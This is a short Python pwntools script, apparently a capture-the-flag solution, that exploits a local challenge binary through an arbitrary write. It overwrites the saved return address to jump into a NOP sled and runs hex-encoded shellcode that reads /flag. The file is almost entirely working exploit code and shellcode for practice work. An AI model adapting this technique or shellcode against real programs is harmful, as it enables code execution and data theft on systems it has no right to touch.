#!/usr/bin/env python3
"""Local exploit. Run inside the instance shell, from /app:

    python3 exp.py            # uses ./chall
    python3 exp.py /app/chall

The binary leaks the address of a stack buffer, then copies an
attacker-chosen 64-bit value to an attacker-chosen address.
The saved return address sits at buffer + 0x28. Overwrite it
with an address inside the argv[1] NOP sled (leak + 0x28 + 0x2400);
execution lands in the sled and slides into the shellcode, which
opens /flag, sends it to stdout, and exits.
"""
import sys

from pwn import *

# Null-free shellcode: open("/flag"), sendfile(1, fd, 0, 0x3e8), exit(0).
shellcode = bytes.fromhex(
    'bb666c616748c1e308b32f534831c0b0024889e74831f60f054831ff48ffc74889c6'
    '4831d24d31d2664181c2e8034831c0b0280f054831c0b03c0f05')

payload = b'\x90' * 0x3000 + shellcode
exe = sys.argv[1] if len(sys.argv) > 1 else './chall'

p = process([exe, payload])
p.recvuntil(b'addr: ')
a = int(p.recvline()[:-1], 0x10) + 0x28
p.sendlineafter(b'Address:', hex(a)[2:].encode('ascii'))
p.sendlineafter(b'Value:', hex(a + 0x2400)[2:].encode('ascii'))
p.interactive()
